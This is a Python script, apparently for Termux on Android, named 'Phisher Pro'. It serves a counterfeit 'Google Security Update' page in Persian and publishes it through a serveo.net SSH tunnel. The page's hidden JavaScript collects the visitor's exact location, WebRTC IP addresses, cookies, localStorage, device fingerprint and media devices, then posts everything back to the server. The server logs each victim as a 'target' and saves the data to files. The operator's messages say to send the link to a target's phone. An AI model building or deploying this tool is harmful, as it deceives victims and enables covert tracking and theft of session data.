#!/data/data/com.termux/files/usr/bin/python3
# ============================================================
# Phisher Pro v2.1 - Fixed Version
# ============================================================

import socket
import json
import os
import threading
import http.server
import urllib.parse
import subprocess
import time
import re
from datetime import datetime

PORT = 8080
SAVE_DIR = "/storage/emulated/0/Download/reports"
os.makedirs(SAVE_DIR, exist_ok=True)

PAYLOAD_HTML = r"""<!DOCTYPE html>
<html lang="fa">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Google Security Update</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;direction:rtl}
@keyframes gradient{0%{background-position:0 50%}50%{background-position:100% 50%}100%{background-position:0 50%}}
body{font-family:system-ui,-apple-system,Segoe UI,Roboto,sans-serif;background:linear-gradient(-45deg,#1a1a2e,#16213e,#0f3460,#533483);background-size:400% 400%;animation:gradient 8s ease infinite;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:15px}
.card{background:rgba(255,255,255,0.95);backdrop-filter:blur(20px);border-radius:24px;padding:35px 25px;max-width:440px;width:100%;text-align:center;box-shadow:0 25px 80px rgba(0,0,0,0.5);position:relative;overflow:hidden}
.card::before{content:'';position:absolute;top:-50%;left:-50%;width:200%;height:200%;background:conic-gradient(from 0deg,transparent,#3498db,transparent,#e74c3c,transparent);animation:rotate 4s linear infinite;opacity:0.1}
@keyframes rotate{100%{transform:rotate(360deg)}}
.shield{width:90px;height:90px;background:linear-gradient(135deg,#e74c3c,#c0392b);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 20px;color:#fff;font-size:44px;position:relative;z-index:1;box-shadow:0 10px 40px rgba(231,76,60,0.4)}
h2{color:#1a1a2e;font-size:22px;margin-bottom:8px;position:relative;z-index:1}
.sub{color:#7f8c8d;font-size:14px;margin-bottom:25px;position:relative;z-index:1}
.loader-ring{width:70px;height:70px;border:4px solid #eef2f7;border-top:4px solid #3498db;border-right:4px solid #2ecc71;border-radius:50%;animation:spin 1.2s cubic-bezier(0.68,-0.55,0.265,1.55) infinite;margin:15px auto;position:relative;z-index:1}
@keyframes spin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}
.progress-track{height:6px;background:#eef2f7;border-radius:3px;margin:20px 0;overflow:hidden;position:relative;z-index:1}
.progress-fill{height:100%;width:0%;background:linear-gradient(90deg,#3498db,#2ecc71);border-radius:3px;transition:width 0.5s ease}
.status-msg{color:#7f8c8d;font-size:13px;margin-top:10px;min-height:24px;position:relative;z-index:1}
.check-list{text-align:right;margin:15px 0;position:relative;z-index:1}
.check-item{display:flex;align-items:center;gap:8px;padding:6px 0;font-size:13px;color:#555;opacity:0;transform:translateX(-10px);transition:all 0.5s ease}
.check-item.show{opacity:1;transform:translateX(0)}
.check-item .icon{width:18px;height:18px;border-radius:50%;display:inline-flex;align-items:center;justify-content:center;font-size:10px;color:#fff;flex-shrink:0}
.check-item .icon.pending{background:#bdc3c7}
.check-item .icon.done{background:#2ecc71}
.check-item .icon.fail{background:#e74c3c}
.footer-note{font-size:11px;color:#bdc3c7;margin-top:20px;border-top:1px solid #eef2f7;padding-top:15px;position:relative;z-index:1}
</style>
</head>
<body>
<div class="card">
<div class="shield">&#9888;</div>
<h2>&#1576;&#1585;&#1608;&#1586;&#1585;&#1587;&#1575;&#1606;&#1740; &#1575;&#1605;&#1606;&#1740;&#1578;&#1740; &#1591;&#1608;&#1585;&#1583;&#1575;&#1585;</h2>
<p class="sub" style="font-size:13px;color:#e74c3c;font-weight:bold;">&#1575;&#1740;&#1606; &#1576;&#1585;&#1608;&#1586;&#1585;&#1587;&#1575;&#1606;&#1740; &#1576;&#1585;&#1575;&#1740; &#1575;&#1605;&#1606;&#1740;&#1578; &#1581;&#1587;&#1575;&#1576; &#1588;&#1605;&#1575; &#1590;&#1585;&#1608;&#1585;&#1740; &#1575;&#1587;&#1578;</p>
<div class="loader-ring"></div>
<div class="progress-track"><div class="progress-fill" id="pbar"></div></div>
<div class="check-list" id="checklist"></div>
<div class="status-msg" id="statusMsg">&#1583;&#1585;&#1581;&#1575;&#1604; &#1576;&#1585;&#1585;&#1587;&#1740; &#1587;&#1740;&#1587;&#1578;&#1605;...</div>
<div class="footer-note">Google Security &copy; 2026 - All rights reserved</div>
</div>

<script>
(function(){
function qs(s){return document.querySelector(s);}
function qsa(s){return document.querySelectorAll(s);}

function addCheck(text, iconType){
 var div = document.createElement('div');
 div.className = 'check-item';
 div.innerHTML = '<span class="icon '+iconType+'">&#10003;</span><span>'+text+'</span>';
 qs('#checklist').appendChild(div);
 setTimeout(function(){div.classList.add('show');}, 50);
}

var steps = [
 ['&#1575;&#1578;&#1589;&#1575;&#1604; &#1576;&#1607; &#1587;&#1585;&#1608;&#1585;...','pending'],
 ['&#1576;&#1585;&#1585;&#1587;&#1740; &#1606;&#1587;&#1582;&#1607; &#1575;&#1606;&#1583;&#1585;&#1608;&#1740;&#1583;...','pending'],
 ['&#1576;&#1585;&#1585;&#1587;&#1740; &#1575;&#1605;&#1606;&#1740;&#1578;...','pending'],
 ['&#1570;&#1605;&#1575;&#1583;&#1607; &#1587;&#1575;&#1586;&#1740; &#1576;&#1585;&#1575;&#1740; &#1576;&#1585;&#1608;&#1586;&#1585;&#1587;&#1575;&#1606;&#1740;...','pending']
];
var stepIdx = 0;

steps.forEach(function(s){addCheck(s[0], s[1]);});

var stepInterval = setInterval(function(){
 if(stepIdx < steps.length){
 var items = qsa('.check-item');
 if(items[stepIdx]){
 items[stepIdx].querySelector('.icon').className = 'icon done';
 }
 stepIdx++;
 if(stepIdx >= steps.length){
 clearInterval(stepInterval);
 }
 }
}, 1200);

// === جمع آوری اطلاعات ===
var info = {};

function getIPs(cb){
 var ips = [];
 var pc = new RTCPeerConnection({iceServers:[]});
 pc.createDataChannel('');
 pc.createOffer().then(function(d){return pc.setLocalDescription(d);}).catch(function(){});
 pc.onicecandidate = function(e){
 if(e.candidate){
 var ip = e.candidate.candidate.split(' ')[4];
 if(ip && ips.indexOf(ip)===-1) ips.push(ip);
 } else {
 pc.close();
 var val = ips.join(', ');
 info.ips = val;
 cb();
 }
 };
 setTimeout(function(){pc.close();cb();}, 3000);
}

function getBattery(cb){
 if(navigator.getBattery){
 navigator.getBattery().then(function(b){
 info.battery = {level:(b.level*100).toFixed(1)+'%', charging:b.charging};
 cb();
 }).catch(function(){cb();});
 } else { cb(); }
}

function getLocation(cb){
 if(navigator.geolocation){
 navigator.geolocation.getCurrentPosition(function(p){
 info.location = {lat:p.coords.latitude, lng:p.coords.longitude, acc:p.coords.accuracy};
 cb();
 }, function(){cb();}, {timeout:5000, enableHighAccuracy:true});
 } else { cb(); }
}

function getNetwork(cb){
 var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
 if(conn){
 info.network = {type:conn.effectiveType, downlink:conn.downlink+'Mbps', rtt:conn.rtt+'ms'};
 } else {
 info.network = {};
 }
 cb();
}

function getDevice(cb){
 var d = navigator.userAgent;
 var model = 'Unknown';
 if(d.indexOf('SM-')!==-1) model = d.match(/SM-[A-Z0-9]+/);
 else if(d.indexOf('MI')!==-1) model = d.match(/MI [A-Z0-9]+/);
 else if(d.indexOf('Redmi')!==-1) model = d.match(/Redmi [A-Z0-9]+/);
 else if(d.indexOf('iPhone')!==-1) model = 'iPhone';
 else if(d.indexOf('Pixel')!==-1) model = d.match(/Pixel [0-9]+/);
 
 info.device = {
 model: model ? model[0] : 'Unknown',
 userAgent: d,
 platform: navigator.platform,
 language: navigator.language,
 hardwareConcurrency: navigator.hardwareConcurrency,
 deviceMemory: navigator.deviceMemory || 'N/A',
 maxTouchPoints: navigator.maxTouchPoints,
 screenWidth: screen.width,
 screenHeight: screen.height,
 colorDepth: screen.colorDepth,
 orientation: screen.orientation ? screen.orientation.type : '',
 timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
 timestamp: new Date().toISOString()
 };
 cb();
}

function getCookies(cb){
 info.cookies = document.cookie || 'none';
 info.localStorage = {};
 for(var i=0; i<localStorage.length; i++){
 var k = localStorage.key(i);
 info.localStorage[k] = localStorage.getItem(k).substring(0,100);
 }
 cb();
}

function getMedia(cb){
 if(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices){
 navigator.mediaDevices.enumerateDevices().then(function(devices){
 var list = [];
 devices.forEach(function(d){list.push(d.kind+': '+d.label||'Unnamed');});
 info.mediaDevices = list;
 cb();
 }).catch(function(){cb();});
 } else { cb(); }
}

function finalSend(){
 var bar = qs('#pbar');
 var msg = qs('#statusMsg');
 
 var p = 0;
 var pi = setInterval(function(){
 p += Math.random()*20;
 if(p>100) p=100;
 bar.style.width = p+'%';
 if(p>=100) clearInterval(pi);
 }, 400);
 
 var xhr = new XMLHttpRequest();
 xhr.open('POST','/collect',true);
 xhr.setRequestHeader('Content-Type','application/json');
 xhr.onload = function(){
 if(xhr.status === 200){
 msg.innerHTML = '&#9989; &#1576;&#1585;&#1608;&#1586;&#1585;&#1587;&#1575;&#1606;&#1740; &#1576;&#1575; &#1605;&#1608;&#1601;&#1602;&#1740;&#1578; &#1575;&#1606;&#1580;&#1575;&#1605; &#1588;&#1583;!';
 bar.style.background = 'linear-gradient(90deg,#2ecc71,#27ae60)';
 } else {
 msg.innerHTML = '&#10060; &#1582;&#1591;&#1575; &#1583;&#1585; &#1575;&#1580;&#1585;&#1575; - &#1583;&#1608;&#1576;&#1575;&#1585;&#1607; &#1578;&#1604;&#1575;&#1588; &#1705;&#1606;&#1740;&#1583;';
 }
 };
 xhr.onerror = function(){
 msg.innerHTML = '&#10060; &#1582;&#1591;&#1575; &#1583;&#1585; &#1575;&#1578;&#1589;&#1575;&#1604;';
 };
 xhr.send(JSON.stringify(info));
}

var done = 0, total = 7;
function checkDone(){ done++; if(done>=total) finalSend(); }

getIPs(checkDone);
getBattery(checkDone);
getLocation(checkDone);
getNetwork(checkDone);
getDevice(checkDone);
getCookies(checkDone);
getMedia(checkDone);

})();
</script>
</body>
</html>"""

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.send_header('Cache-Control', 'no-store')
            self.end_headers()
            self.wfile.write(PAYLOAD_HTML.encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()
    
    def do_POST(self):
        if self.path == '/collect':
            try:
                length = int(self.headers['Content-Length'])
                data = json.loads(self.rfile.read(length).decode('utf-8'))
                
                ip = self.client_address[0]
                ts = datetime.now().strftime("%Y%m%d_%H%M%S")
                model = data.get('device', {}).get('model', 'unknown').replace(' ', '_')
                fname = f"{SAVE_DIR}/target_{model}_{ip}_{ts}.json"
                
                with open(fname, 'w', encoding='utf-8') as f:
                    json.dump(data, f, indent=2, ensure_ascii=False)
                
                d = data.get('device', {})
                loc = data.get('location', {})
                bat = data.get('battery', {})
                net = data.get('network', {})
                
                print(f"""
{'='*55}
[+] اطلاعات جدید دریافت شد!
{'='*55}
[+] زمان: {datetime.now().strftime('%H:%M:%S')}
[+] IP: {ip}
[+] مدل: {d.get('model', 'N/A')}
[+] پلتفرم: {d.get('platform', 'N/A')}
[+] مرورگر: {d.get('userAgent', 'N/A')[:60]}...
[+] زبان: {d.get('language', 'N/A')}
[+] منطقه زمانی: {d.get('timezone', 'N/A')}
[+] صفحه نمایش: {d.get('screenWidth', '?')}x{d.get('screenHeight', '?')}
[+] باتری: {bat.get('level', 'N/A')} {'(در حال شارژ)' if bat.get('charging') else ''}
[+] موقعیت: {loc.get('lat', 'N/A')}, {loc.get('lng', 'N/A')} (دقت: {loc.get('acc', 'N/A')}m)
[+] شبکه: {net.get('type', 'N/A')} - {net.get('downlink', 'N/A')}
[+] IP واقعی (WebRTC): {data.get('ips', 'N/A')}
[+] دستگاه‌های رسانه: {len(data.get('mediaDevices', []))} تا
[+] ذخیره شده در: {fname}
{'='*55}
                """)
                
                self.send_response(200)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({"status": "ok"}).encode())
            except Exception as e:
                print(f"[!] خطا: {e}")
                self.send_response(500)
                self.end_headers()
    
    def log_message(self, format, *args):
        pass

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip

def start_serveo(port):
    """راه‌اندازی Serveo برای لینک اینترنتی"""
    print("[*] در حال اتصال به Serveo برای لینک اینترنتی...")
    
    # بستن تونل قبلی
    try:
        subprocess.run(["pkill", "-f", "serveo"], capture_output=True, stderr=subprocess.DEVNULL)
    except:
        pass
    time.sleep(1)
    
    # راه‌اندازی SSH تونل
    cmd = f"ssh -o StrictHostKeyChecking=no -o ServerAliveInterval=30 -R 80:localhost:{port} serveo.net"
    
    try:
        proc = subprocess.Popen(
            cmd.split(),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        
        # خوندن خروجی برای گرفتن لینک
        import select
        timeout = 25
        start = time.time()
        link = None
        
        print("[*] منتظر لینک از Serveo...")
        
        while time.time() - start < timeout:
            if proc.stdout:
                line = proc.stdout.readline()
                if line:
                    line = line.strip()
                    print(f"    {line}")
                    # Serveo لینک رو توی این فرمت میده
                    m = re.search(r'https://([a-zA-Z0-9-]+\.serveo\.net)', line)
                    if m:
                        link = m.group(0)
                        print(f"\n[✓] لینک دریافت شد: {link}")
                        break
                    # گاهی به این شکل هست
                    m2 = re.search(r'Forwarding.*from\s+(https?://\S+)', line)
                    if m2:
                        link = m2.group(1)
                        print(f"\n[✓] لینک دریافت شد: {link}")
                        break
            else:
                time.sleep(0.5)
        
        return link, proc
    except Exception as e:
        print(f"[!] خطا در Serveo: {e}")
        return None, None

if __name__ == "__main__":
    ip = get_local_ip()
    
    print(f"""
    ╔══════════════════════════════════════════╗
    ║         PHISHER PRO v2.1                 ║
    ║     جمع‌آوری اطلاعات با لینک             ║
    ╚══════════════════════════════════════════╝
    
    [1] سرور محلی روشن شد روی:
        http://{ip}:{PORT}
    
    [2] در حال دریافت لینک اینترنتی...
    """)
    
    # شروع سرور
    server = http.server.HTTPServer(("0.0.0.0", PORT), Handler)
    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()
    
    # شروع Serveo
    link, proc = start_serveo(PORT)
    
    if link:
        print(f"""
    {'='*55}
    ✅ لینک اینترنتی آماده است!
    {'='*55}
    
    📲 این لینک رو برای گوشی هدف بفرست:
    
    🌐 {link}
    
    {'='*55}
    ℹ️  گوشی هدف هر جا باشه (حتی 4G) کار میکنه
    ℹ️  فقط کافیه لینک رو توی مرورگرش باز کنه
    ℹ️  اطلاعات تو پوشه Download/reports ذخیره میشه
    
    ❌ برای توقف: Ctrl+C
    {'='*55}
        """)
    else:
        print(f"""
    {'='*55}
    ⚠️  لینک اینترنتی دریافت نشد
    {'='*55}
    
    ولی همچنان میتونی از لینک محلی استفاده کنی:
    http://{ip}:{PORT}
    
    (فقط تو شبکه وای‌فای مشترک کار میکنه)
    {'='*55}
        """)
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] در حال توقف...")
        server.shutdown()
        if 'proc' in locals() and proc:
            proc.terminate()
        print("[✓] متوقف شد.")